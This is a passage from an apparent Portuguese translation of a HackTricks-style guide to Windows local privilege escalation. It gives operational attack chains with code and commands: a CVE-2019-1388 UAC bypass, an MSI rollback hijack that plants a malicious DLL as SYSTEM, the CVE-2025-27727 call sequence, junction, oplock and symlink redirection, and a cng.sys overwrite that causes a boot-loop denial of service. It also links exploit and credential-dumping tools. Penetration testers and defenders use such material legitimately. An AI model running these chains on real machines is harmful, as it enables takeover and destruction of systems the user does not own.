- Cada evento grava o `InitContext`, controlado pelo invasor, de `Initialize` nesse identificador. Registre um aplicativo de linha com `LRegisterRequestRecipient` (`Req_Func 61`), acione `TRequestMakeCall` (`Req_Func 121`), obtenha os dados por meio de `GetAsyncEvents` (`Req_Func 0`) e, em seguida, cancele o registro/desligue para repetir gravações determinísticas.
- Adicione-se a `[TapiAdministrators]` em `C:\Windows\TAPI\tsec.ini`, reconecte-se e, em seguida, chame `GetUIDllName` com o caminho de uma DLL arbitrária para executar `TSPI_providerUIIdentify` como `NETWORK SERVICE`.

Mais detalhes:

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>Diversos

### <span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>Extensões de arquivo que podem executar coisas no Windows

Confira a página **[https://filesec.io/](https://filesec.io/)**

### <span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>Abuso de manipuladores de protocolo / ShellExecute por meio de renderizadores Markdown

Links Markdown clicáveis encaminhados para `ShellExecuteExW` podem acionar manipuladores de URI perigosos (`file:`, `ms-appinstaller:` ou qualquer esquema registrado) e executar arquivos controlados por um invasor como o usuário atual. Consulte:

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**Monitoramento de linhas de comando em busca de senhas**

Ao obter um shell como usuário, pode haver tarefas agendadas ou outros processos em execução que **passam credenciais na linha de comando**. O script abaixo captura as linhas de comando dos processos a cada dois segundos e compara o estado atual com o anterior, exibindo quaisquer diferenças.

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>Roubo de senhas de processos

## <span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>De usuário com poucos privilégios a NT\AUTHORITY SYSTEM (CVE-2019-1388) / Bypass de UAC

Se você tiver acesso à interface gráfica (por console ou RDP) e o UAC estiver habilitado, em algumas versões do Microsoft Windows é possível executar um terminal ou qualquer outro processo como "NT\AUTHORITY SYSTEM" a partir de um usuário sem privilégios.

Isso possibilita escalar privilégios e contornar o UAC ao mesmo tempo, usando a mesma vulnerabilidade. Além disso, não é necessário instalar nada e o binário usado durante o processo é assinado e fornecido pela Microsoft.

Alguns dos sistemas afetados são:

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

Para explorar esta vulnerabilidade, é necessário seguir estas etapas:

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

Todos os arquivos e informações necessários estão no seguinte repositório do GitHub:

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>De administrador com integridade média para nível de integridade alto / Bypass de UAC

Leia isto para **saiba mais sobre os níveis de integridade**:


{{#ref}}
integrity-levels.md
{{#endref}}

Em seguida, **leia isto para saber mais sobre o UAC e os bypasses de UAC:**


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>Carregar junções de diretório em uma raiz servida

Um aplicativo pode criar um subdiretório de upload previsível, gravar nele um nome de arquivo fornecido pelo chamador e, em seguida, processar o arquivo. Se um usuário com poucos privilégios puder remover e substituir esse subdiretório por uma junção NTFS antes da gravação no lado do servidor, a gravação poderá seguir a junção até um diretório servido pela Web. Um script colocado nesse local poderá ser executado com a identidade do serviço Web, se o servidor executar esse tipo de arquivo. Esse é um limite de gravação arbitrária específico do aplicativo; um diretório de uploads gravável ou uma junção existente, por si só, não comprovam essa possibilidade.

Verifique a construção exata do caminho e o momento em que ocorre no manipulador de upload, as permissões efetivas do usuário para excluir/criar o subdiretório, as ACLs efetivas do destino, se o processo de gravação segue pontos de nova análise e se o servidor Web executa arquivos nesse destino. Confirme separadamente as identidades dos processos de gravação e do servidor Web. Um inventário passivo pode mostrar as ACLs dos diretórios e os metadados de nova análise, mas não pode determinar o comportamento do manipulador nem uma futura troca da junção. Se a execução ocorrer em uma conta de serviço, inspecione o **token real do processo** antes de considerar qualquer caminho separado envolvendo privilégios de token.

## <span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>Limpeza de tarefas agendadas privilegiadas acionada por WNF

Uma tarefa agendada que nega a execução manual ainda pode expor um acionador acessível a usuários sem privilégios. Ao auditar uma tarefa privilegiada, exporte o XML e inspecione **todos os** gatilhos, bem como a DACL, o principal e a ação da tarefa. Em particular, um `WnfStateChangeTrigger` identifica um estado do Windows Notification Facility (WNF); se esse estado protegível permitir que o usuário atual publique uma atualização, o usuário poderá iniciar indiretamente a tarefa com a identidade configurada para ela, apesar de `<AllowStartOnDemand>false</AllowStartOnDemand>`.<sup>[[43]](#references)</sup>

Por exemplo, a tarefa Recall `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` era executada como SYSTEM, aceitava atualizações do estado WNF `7508BCA32C079E41` feitas por um usuário padrão e, em seguida, inspecionava `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}`, mesmo quando o Recall estava desabilitado.<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

Para testar a possibilidade de acionamento, resolva `ZwUpdateWnfStateData` de `ntdll.dll`, envie uma atualização vazia para o nome de estado de oito bytes e correlacione o status de retorno com os dados da última execução da tarefa ou a atividade do Procmon. A sonda reduzida a seguir usa a sequência de bytes do exemplo da tarefa Recall; substitua-a pelos bytes exportados para a tarefa em teste.<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>Transformar a limpeza recursiva em exclusão privilegiada

O recurso útil não é apenas o gatilho, mas uma rotina de limpeza privilegiada que aceita um diretório controlado pelo invasor. Rastreie a operação desde a enumeração até a mutação final: descoberta de perfil/sessão, filhos selecionados por curinga, `SHCreateItemFromParsingName` e `IFileOperation::DeleteItem` são fortes indícios de que um caminho previamente verificado será percorrido recursivamente mais tarde. Se os descendentes não forem abertos relativamente a identificadores de diretório confiáveis e validados antes da exclusão, um invasor poderá alterar a resolução entre a enumeração e o uso.<sup>[[43]](#references)</sup>

Combine o gatilho WNF com a [substituição por oplock, junção e link simbólico do Object Manager](#from-folder-contents-delete-to-system-eop) descrita abaixo: o oplock pausa a rotina de limpeza depois que ela seleciona o filho legítimo, enquanto o ancestral gravável é substituído, de modo que a exclusão privilegiada, ao ser retomada, seja resolvida por meio de `\RPC Control` até o destino protegido. Na cadeia do Recall, isso resultou na exclusão de `C:\Config.Msi` pelo SYSTEM, necessária para a técnica documentada de reversão do MSI.<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>Descendentes aninhados contornam correções superficiais para pontos de nova análise

Validar apenas a raiz controlada pelo invasor e seu filho imediato não protege uma exclusão recursiva baseada em caminho. Mantenha esses objetos verificados legítimos e mova a substituição por junção/oplock para um filho adicional abaixo deles; `IFileOperation::DeleteItem` acabará alcançando o descendente não validado e seguirá seu novo destino. A CVE-2026-20941 resultou exatamente dessa classe de correção incompleta: depois que o primeiro patch do Recall validou `UKP` e o diretório com formato de GUID, manteve a antiga operação de exclusão recursiva.<sup>[[43]](#references)</sup>

O padrão seguro é abrir **todos os descendentes** relativamente a um identificador de diretório já confiável, obter e verificar o caminho/objeto final resolvido e aplicar a disposição de exclusão a esse identificador verificado. Não valide um prefixo para depois voltar à exclusão recursiva baseada em caminho. Durante a revisão do patch, inspecione também as estruturas no ponto real da chamada: neste caso, a inspeção em tempo de execução de `OBJECT_ATTRIBUTES` em `NtCreateFile` mostrou um `RootDirectory` não nulo e um nome relativo `{GUID}\\secure_file.lock`, refutando a saída enganosa do descompilador que sugeria uma segunda primitiva `FILE_DELETE_ON_CLOSE`.<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>De exclusão/movimentação/renomeação arbitrária de pastas à EoP para SYSTEM

A técnica descrita [**nesta postagem do blog**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks) com um código de exploração [**disponível aqui**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs).<sup>[[31]](#references)[[32]](#references)</sup>

O ataque consiste basicamente em abusar do recurso de reversão do Windows Installer para substituir arquivos legítimos por arquivos maliciosos durante o processo de desinstalação. Para isso, o atacante precisa criar um **instalador MSI malicioso** que será usado para sequestrar a pasta `C:\Config.Msi`, que será posteriormente usada pelo Windows Installer para armazenar arquivos de reversão durante a desinstalação de outros pacotes MSI, cujos arquivos de reversão teriam sido modificados para conter a carga maliciosa.

### <span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Injeção de caminho de limpeza do Windows Installer COM (CVE-2025-27727)

Um cliente com poucos privilégios pode acessar o serviço `msiexec.exe` do SYSTEM por meio do objeto COM `CMsiConfigurationManager` (CLSID/IID `{000C101C-0000-0000-C000-000000000046}`). A engenharia reversa identificou as chamadas relevantes de `IMsiServer` como `MsiBeginTransactionW` no deslocamento `0xA0` da vtable, `SetEEUIDirectoryAndFilter` em `0xC8` e `CleanupTempPackages` em `0x50`. Esses nomes e deslocamentos foram obtidos por engenharia reversa e podem variar entre compilações.<sup>[[41]](#references)</sup>

Para um usuário que não é administrador, `SetEEUIDirectoryAndFilter` personifica o chamador somente ao abrir o caminho fornecido com `DELETE`, `FILE_FLAG_BACKUP_SEMANTICS` e `FILE_FLAG_OPEN_REPARSE_POINT`. Isso comprova que o chamador pode excluir o diretório e evita seguir um ponto de nova análise, mas **não** vincula o objeto de arquivo verificado à limpeza posterior nem comprova que ele foi criado pelo Windows Installer.<sup>[[41]](#references)</sup>

Após `MsiBeginTransactionW`, `SetEEUIDirectoryAndFilter` agenda o caminho como uma pasta, independentemente do argumento de filtro do chamador. O serviço grava um valor `REG_DWORD` nomeado em `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages`: o nome do valor é o caminho controlado pelo chamador e os dados `0x00000002` indicam a pasta. `CleanupTempPackages(NULL, FALSE)` então inicia diretamente a limpeza. O processo de trabalho elevado enumera os valores do Registro e passa as entradas de pasta para `FDeleteFolder` recursivo sem verificar a procedência do caminho. Se a remoção normal falhar, o código também chama `LockdownPath`, limpa os atributos do arquivo e tenta novamente.<sup>[[41]](#references)</sup>

A sequência mínima de chamadas recuperada de `msi.dll` é:<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

O primitivo útil é a reutilização do caminho, e não o redirecionamento por junção. Registre um `C:\Config.Msi` criado pelo atacante, remova-o e deixe que o Windows Installer recrie posteriormente o mesmo caminho com dados de reversão protegidos. A limpeza confia no nome obsoleto de `TempPackages` e exclui o novo diretório como SYSTEM. Isso contorna o limite pretendido por `FILE_FLAG_OPEN_REPARSE_POINT` e a mitigação de confiança em redirecionamentos, pois não é necessário nenhum ponto de nova análise.<sup>[[41]](#references)</sup>

Esse primitivo de exclusão se encaixa na cadeia de reversão abaixo: preservar o registro separado `Installer\Folders`, excluir o `C:\Config.Msi` protegido, recriá-lo com uma DACL NULL e manter um identificador com permissão `WRITE_DAC` antes que o instalador reforce a DACL. O identificador aberto previamente pode restaurar uma DACL permissiva com `NtSetSecurityObject`, após o que o arquivo `.rbs` gerado pode ser substituído antes que a reversão seja retomada.<sup>[[41]](#references)</sup>

A Microsoft corrigiu o caminho impedindo que `CMsiTransaction::SetEEUIDirectoryAndFilter` chame `ScheduleFileOrFolderDelete` quando o novo recurso de controle estiver habilitado. A chamada COM ainda pode retornar sucesso, mas deixa de inserir o caminho controlado pelo atacante em `TempPackages`. Instale as atualizações de segurança do Windows de abril de 2025, em vez de usar o retorno bem-sucedido do método como teste da correção.<sup>[[41]](#references)[[42]](#references)</sup>

A técnica resumida é a seguinte:

1. **Etapa 1 – Preparação para o sequestro (deixe `C:\Config.Msi` vazio)**

- Etapa 1: Instalar o MSI
    - Crie um `.msi` que instale um arquivo inofensivo (por exemplo, `dummy.txt`) em uma pasta com permissão de gravação (`TARGETDIR`).
    - Marque o instalador como **"compatível com UAC"**, para que um **usuário sem privilégios de administrador** possa executá-lo.
    - Mantenha um **identificador** aberto para o arquivo após a instalação.

- Etapa 2: Iniciar a desinstalação
    - Desinstale o mesmo `.msi`.
    - O processo de desinstalação começa a mover arquivos para `C:\Config.Msi` e renomeá-los como arquivos `.rbf` (cópias de segurança para reversão).
    - **Consulte o identificador de arquivo aberto** usando `GetFinalPathNameByHandle` para detectar quando o arquivo se torna `C:\Config.Msi\<random>.rbf`.

- Etapa 3: Sincronização personalizada
    - O `.msi` inclui uma **ação de desinstalação personalizada (`SyncOnRbfWritten`)** que:
        - Sinaliza quando `.rbf` tiver sido gravado.
        - Em seguida, **aguarda** outro evento antes de continuar a desinstalação.

- Etapa 4: Impedir a exclusão de `.rbf`
    - Quando receber o sinal, **abra o arquivo `.rbf`** sem `FILE_SHARE_DELETE` — isso **impede que ele seja excluído**.
    - Em seguida, **envie um sinal de volta** para que a desinstalação possa ser concluída.
    - O Windows Installer não consegue excluir o `.rbf` e, como não consegue excluir todo o conteúdo, **`C:\Config.Msi` não é removida**.

- Etapa 5: Excluir `.rbf` manualmente
    - Você (o invasor) exclui o arquivo `.rbf` manualmente.
    - Agora, **`C:\Config.Msi` está vazio**, pronto para ser sequestrado.

> Neste ponto, **acione a vulnerabilidade de exclusão arbitrária de pastas no nível do SYSTEM** para excluir `C:\Config.Msi`.

2. **Etapa 2 – Substituição dos scripts de reversão por scripts maliciosos**

- Etapa 6: Recriar `C:\Config.Msi` com ACLs permissivas
    - Recrie você mesmo a pasta `C:\Config.Msi`.
    - Defina **ACLs fracas (DACLs)** (por exemplo, Everyone:F) e **mantenha um identificador aberto** com `WRITE_DAC`.

- Etapa 7: execute outra instalação
    - Instale novamente o `.msi`, com:
        - `TARGETDIR`: local com permissão de gravação.
        - `ERROROUT`: uma variável que provoca uma falha forçada.
    - Esta instalação será usada para acionar o **rollback** novamente, que lê `.rbs` e `.rbf`.

- Etapa 8: monitore o `.rbs`
    - Use `ReadDirectoryChangesW` para monitorar `C:\Config.Msi` até que apareça um novo `.rbs`.
    - Capture o nome do arquivo.

- Etapa 9: sincronize antes do rollback
    - O `.msi` contém uma **ação de instalação personalizada (`SyncBeforeRollback`)** que:
        - Sinaliza um evento quando o `.rbs` é criado.
        - Em seguida, **aguarda** antes de continuar.

- Etapa 10: reaplique a ACL fraca
    - Após receber o evento `.rbs created`:
        - O Windows Installer **reaplica ACLs fortes** a `C:\Config.Msi`.
        - Mas, como você ainda tem um identificador com `WRITE_DAC`, pode **reaplicar ACLs fracas** novamente.

> As ACLs são **aplicadas somente quando o identificador é aberto**, então você ainda pode gravar na pasta.

- Etapa 11: solte um `.rbs` e um `.rbf` falsos
    - Substitua o arquivo `.rbs` por um **script de rollback falso** que instrui o Windows a:
        - Restaurar seu arquivo `.rbf` (DLL maliciosa) em um **local privilegiado** (por exemplo, `C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`).
    - Solte seu `.rbf` falso contendo uma **DLL de carga maliciosa em nível SYSTEM**.

- Etapa 12: acione o rollback
    - Sinalize o evento de sincronização para que o instalador continue.
    - Uma **ação personalizada do tipo 19 (`ErrorOut`)** está configurada para **falhar intencionalmente na instalação** em um ponto conhecido.
    - Isso faz com que a **reversão comece**.

- Etapa 13: o SYSTEM instala sua DLL
    - Instalador do Windows:
        - Lê seu `.rbs` malicioso.
        - Copia sua DLL `.rbf` para o local de destino.
    - Agora você tem sua **DLL maliciosa em um caminho carregado pelo SYSTEM**.

- Etapa final: executar código como SYSTEM
    - Execute um **binário confiável com elevação automática** (por exemplo, `osk.exe`) que carregue a DLL cujo carregamento você sequestrou.
    - **Bum**: seu código é executado **como SYSTEM**.


### <span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>Da exclusão/movimentação/renomeação arbitrária de arquivos à EoP como SYSTEM

A principal técnica de reversão do MSI (a anterior) pressupõe que você possa excluir uma **pasta inteira** (por exemplo, `C:\Config.Msi`). Mas e se a sua vulnerabilidade permitir apenas a **exclusão arbitrária de arquivos** ?

Você pode explorar os **mecanismos internos do NTFS**: toda pasta tem um fluxo de dados alternativo oculto chamado:

```
C:\SomeFolder::$INDEX_ALLOCATION
```

Esse fluxo armazena os **metadados do índice** da pasta.

Assim, se você **excluir o fluxo `::$INDEX_ALLOCATION`** de uma pasta, o NTFS **remove a pasta inteira** do sistema de arquivos.

Você pode fazer isso usando APIs padrão de exclusão de arquivos, como:
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> Embora você esteja chamando uma API para excluir um *arquivo* , ela **exclui a própria pasta**.

### <span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>Da exclusão do conteúdo de uma pasta à EoP como SYSTEM
E se sua primitiva não permitir excluir arquivos/pastas arbitrários, mas **permitir excluir o conteúdo de uma pasta controlada por um invasor**?

1. Etapa 1: configurar uma pasta e um arquivo chamariz
- Crie: `C:\temp\folder1`
- Dentro dela: `C:\temp\folder1\file1.txt`

2. Etapa 2: colocar um **oplock** em `file1.txt`
- O oplock **pausa a execução** quando um processo privilegiado tenta excluir `file1.txt`.

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. Etapa 3: Acione o processo SYSTEM (por exemplo, `SilentCleanup`)
- Esse processo verifica pastas (por exemplo, `%TEMP%`) e tenta excluir seu conteúdo.
- Quando chega a `file1.txt`, o **oplock é acionado** e transfere o controle para seu callback.

4. Etapa 4: Dentro do callback do oplock – redirecione a exclusão

- Opção A: Mova `file1.txt` para outro local
    - Isso esvazia `folder1` sem interromper o oplock.
    - Não exclua `file1.txt` diretamente — isso liberaria o oplock prematuramente.

- Opção B: Converta `folder1` em uma **junção**:

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- Opção C: Crie um **link simbólico** em `\RPC Control`:
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> Isso tem como alvo o fluxo interno do NTFS que armazena os metadados da pasta — excluí-lo exclui a pasta.

5. Etapa 5: Libere o oplock
- O processo SYSTEM continua e tenta excluir `file1.txt`.
- Mas agora, devido à junção + ao link simbólico, na verdade ele está excluindo:
```
C:\Config.Msi::$INDEX_ALLOCATION
```

**Resultado**: `C:\Config.Msi` é excluída pelo SYSTEM.

### <span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>Da criação de pastas arbitrárias à negação de serviço permanente

Explore uma primitiva que permite **criar uma pasta arbitrária como SYSTEM/admin** — mesmo que **você não possa gravar arquivos** ou **definir permissões fracas**.

Crie uma **pasta** (não um arquivo) com o nome de um **driver crítico do Windows**, por exemplo:
```
C:\Windows\System32\cng.sys
```

- Esse caminho normalmente corresponde ao driver em modo kernel `cng.sys`.
- Se você **criá-lo previamente como uma pasta**, o Windows não conseguirá carregar o driver real durante a inicialização.
- Em seguida, o Windows tenta carregar `cng.sys` durante a inicialização.
- Ele encontra a pasta, **não consegue localizar o driver real** e **trava ou interrompe a inicialização**.
- Não há **alternativa** nem **recuperação** sem intervenção externa (por exemplo, reparo da inicialização ou acesso ao disco).

### <span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>De caminhos privilegiados de logs/backup e links simbólicos OM à sobrescrita arbitrária de arquivos/negação de serviço na inicialização

Quando um **serviço privilegiado** grava logs/exportações em um caminho lido de uma **configuração gravável**, redirecione esse caminho com **links simbólicos do Object Manager + pontos de montagem NTFS** para transformar a gravação privilegiada em uma sobrescrita arbitrária (mesmo **sem** SeCreateSymbolicLinkPrivilege).<sup>[[15]](#references)</sup>

**Requisitos**
- O arquivo de configuração que armazena o caminho de destino pode ser gravado pelo invasor (por exemplo, `%ProgramData%\...\.ini`).
- Capacidade de criar um ponto de montagem para `\RPC Control` e um link simbólico de arquivo OM (James Forshaw [symboliclink-testing-tools](https://github.com/googleprojectzero/symboliclink-testing-tools)).<sup>[[16]](#references)[[17]](#references)</sup>
- Uma operação privilegiada que grava nesse caminho (log, exportação, relatório).

**Exemplo de cadeia**
1. Leia o arquivo de configuração para recuperar o destino do log privilegiado, por exemplo, `SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt` em `C:\ProgramData\ICONICS\IcoSetup64.ini`.
2. Redirecione o caminho sem privilégios de administrador:
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. Aguarde o componente privilegiado gravar o log (por exemplo, o administrador aciona "enviar SMS de teste"). A gravação agora será feita em `C:\Windows\System32\cng.sys`.
4. Inspecione o destino sobrescrito (analisador hexadecimal/PE) para confirmar a corrupção; a reinicialização força o Windows a carregar o caminho do driver adulterado → **DoS em loop de inicialização**. Isso também se aplica a qualquer arquivo protegido que um serviço privilegiado abra para gravação.

> Normalmente, `cng.sys` é carregado de `C:\Windows\System32\drivers\cng.sys`, mas, se houver uma cópia em `C:\Windows\System32\cng.sys`, ela poderá ser tentada primeiro, tornando-a um destino confiável para DoS com dados corrompidos.



## <span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**De integridade alta para Sistema**

### <span class="translation-source-anchor" id="new-service"></span>**Novo serviço**

Se você já estiver executando um processo com integridade alta, o **caminho para SYSTEM** pode ser fácil: basta **criar e executar um novo serviço**:

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> Ao criar um binário de serviço, certifique-se de que ele seja um serviço válido ou que execute rapidamente as ações necessárias, pois será encerrado em 20 segundos se não for um serviço válido.

### AlwaysInstallElevated

Em um processo com integridade alta, você pode tentar **habilitar as entradas do registro AlwaysInstallElevated** e **instalar** um shell reverso usando um pacote _**.msi**_ .\
[Mais informações sobre as chaves do registro envolvidas e como instalar um pacote _.msi_ estão disponíveis aqui.](#alwaysinstallelevated)

### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>De integridade alta + privilégio SeImpersonate para Sistema

**Você pode** [**encontrar o código aqui**](seimpersonate-from-high-to-system.md).

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>De SeDebug + SeImpersonate para privilégios de token completo

Se você tiver esses privilégios de token (provavelmente os encontrará em um processo que já esteja com integridade alta), poderá **abrir quase qualquer processo** (exceto processos protegidos) com o privilégio SeDebug, **copiar o token** do processo e criar um **processo arbitrário com esse token**.\
Com essa técnica, geralmente é **selecionado qualquer processo em execução como SYSTEM com todos os privilégios do token** (_sim, você pode encontrar processos SYSTEM sem todos os privilégios do token_).\
**Você pode encontrar um** [**exemplo de código que executa a técnica proposta aqui**](sedebug-+-seimpersonate-copy-token.md).

### <span class="translation-source-anchor" id="named-pipes"></span>**Pipes nomeados**

Esta técnica é usada pelo meterpreter para escalar privilégios em `getsystem`. A técnica consiste em **criar um pipe e, em seguida, criar/abusar de um serviço para gravar nele**. Então, o **servidor** que criou o pipe usando o privilégio **`SeImpersonate`** poderá **personificar o token** do cliente do pipe (o serviço), obtendo privilégios de SYSTEM.\
Se quiser [**saber mais sobre pipes nomeados, leia isto**](#named-pipe-client-impersonation).\
Se quiser ler um exemplo de [**como passar de alta integridade para System usando pipes nomeados, leia isto**](from-high-integrity-to-system-with-name-pipes.md).

### <span class="translation-source-anchor" id="dll-hijacking"></span>Sequestro de DLL

Se você conseguir **sequestrar uma DLL** que esteja sendo **carregada** por um **processo** executado como **SYSTEM** , poderá executar código arbitrário com essas permissões. Portanto, o sequestro de DLL também é útil para esse tipo de escalação de privilégios e, além disso, é muito **mais fácil de realizar a partir de um processo de alta integridade** , pois ele terá **permissões de gravação** nas pastas usadas para carregar DLLs.\
**Você pode** [**saiba mais sobre o sequestro de DLL aqui**](dll-hijacking/index.html).

### <span class="translation-source-anchor" id="from-administrator-or-network-service-to-system"></span>**De Administrador ou Serviço de Rede para System**

- [https://github.com/sailay1996/RpcSsImpersonator](https://github.com/sailay1996/RpcSsImpersonator)
- [https://decoder.cloud/2020/05/04/from-network-service-to-system/](https://decoder.cloud/2020/05/04/from-network-service-to-system/)
- [https://github.com/decoder-it/NetworkServiceExploit](https://github.com/decoder-it/NetworkServiceExploit)

### <span class="translation-source-anchor" id="from-local-service-or-network-service-to-full-privs"></span>De SERVIÇO LOCAL ou SERVIÇO DE REDE para privilégios totais

**Leia:** [**https://github.com/itm4n/FullPowers**](https://github.com/itm4n/FullPowers)

## <span class="translation-source-anchor" id="more-help"></span>Mais ajuda

[Binários estáticos do impacket](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="useful-tools"></span>Ferramentas úteis

**Melhor ferramenta para procurar vetores de escalação de privilégios locais no Windows:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

**PS**

[**PrivescCheck**](https://github.com/itm4n/PrivescCheck)\
[**PowerSploit-Privesc(PowerUP)**](https://github.com/PowerShellMafia/PowerSploit) **-- Verifica configurações incorretas e arquivos confidenciais (**[**verifique aqui**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)**). Detectado.**\
[**JAWS**](https://github.com/411Hall/JAWS) **-- Verifique algumas possíveis configurações incorretas e reúna informações (**[**consulte aqui**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)).\
[**privesc** ](https://github.com/enjoiz/Privesc)**-- Verifica configurações incorretas**\
[**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) **-- Extrai informações de sessões salvas do PuTTY, WinSCP, SuperPuTTY, FileZilla e RDP. Use -Thorough localmente.**\
[**Invoke-WCMDump**](https://github.com/peewpw/Invoke-WCMDump) **-- Extrai credenciais do Gerenciador de Credenciais. Detectado.**\
[**DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray) **-- Testar as senhas coletadas no domínio**\
[**Inveigh**](https://github.com/Kevin-Robertson/Inveigh) **-- O Inveigh é uma ferramenta de falsificação de ADIDNS/LLMNR/mDNS e de ataque man-in-the-middle para PowerShell.**\
[**WindowsEnum**](https://github.com/absolomb/WindowsEnum/blob/master/WindowsEnum.ps1) **-- Enumeração básica do Windows para elevação de privilégios**\
[~~**Sherlock**~~](https://github.com/rasta-mouse/Sherlock) **~~**~~ -- Procurar vulnerabilidades conhecidas de elevação de privilégios (OBSOLETO, substituído pelo Watson)\
[~~**WINspect**~~](https://github.com/A-mIn3/WINspect) -- Verificações locais **(requer direitos de administrador)**

**Executável**

[**Watson**](https://github.com/rasta-mouse/Watson) -- Procurar vulnerabilidades conhecidas de elevação de privilégios (precisa ser compilado com o VisualStudio) ([**pré-compilado**](https://github.com/carlospolop/winPE/tree/master/binaries/watson))\
